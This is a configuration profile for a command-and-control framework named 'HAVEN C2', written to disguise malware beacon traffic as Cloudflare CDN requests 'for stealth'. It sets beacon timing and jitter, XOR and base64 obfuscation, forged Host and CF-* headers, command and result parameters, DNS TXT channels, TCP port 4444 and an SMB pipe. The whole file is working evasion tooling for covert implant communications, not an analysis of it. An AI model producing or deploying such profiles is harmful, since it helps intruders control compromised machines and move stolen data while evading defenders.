# HAVEN C2 — Cloudflare Profile
# Mimics Cloudflare CDN traffic for stealth

set user_agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36";
set sleep 300;
set jitter 10;
set encryption "xor";
set xor_key 0xEE;
set base64_url_safe true;
set http_get_uri "/cdn-cgi/";
set http_post_uri "/cdn-cgi/";
set metadata_prepend "C";
set metadata_append "F";

http-get {
    header "Host" "cloudflare.com";
    header "Accept" "*/*";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
    header "CF-Connecting-IP" "192.168.1.1";
    header "CF-IPCountry" "US";
    header "CF-Ray" "XXXXXXXXXXXXXXXXXXXX-XXX";
    parameter "cmd" "beacon";
    parameter "id" "XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX";
}

http-post {
    header "Host" "cloudflare.com";
    header "Content-Type" "application/octet-stream";
    header "Accept" "*/*";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
    header "CF-Connecting-IP" "192.168.1.1";
    header "CF-IPCountry" "US";
    header "CF-Ray" "XXXXXXXXXXXXXXXXXXXX-XXX";
    parameter "cmd" "result";
    parameter "id" "XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX";
}

metadata {
    prepend "C";
    append "F";
    xor 0xEE;
    base64 true;
    mask 0;
}

dns {
    domain "cloudflare.com";
    subdomain "cdn";
    record_types ["TXT", "A"];
}

tcp {
    port 4444;
}

smb {
    pipe "cloudflare";
}
